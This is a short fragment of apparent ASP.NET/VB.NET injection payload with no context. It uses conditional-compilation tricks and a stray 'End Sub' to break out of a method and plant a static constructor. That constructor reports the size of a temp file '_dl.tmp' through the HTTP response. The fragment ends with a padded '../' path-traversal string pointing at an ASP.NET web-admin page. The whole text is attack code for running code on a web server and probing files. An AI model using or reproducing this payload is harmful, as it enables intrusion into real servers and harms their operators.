:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'64d28319/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..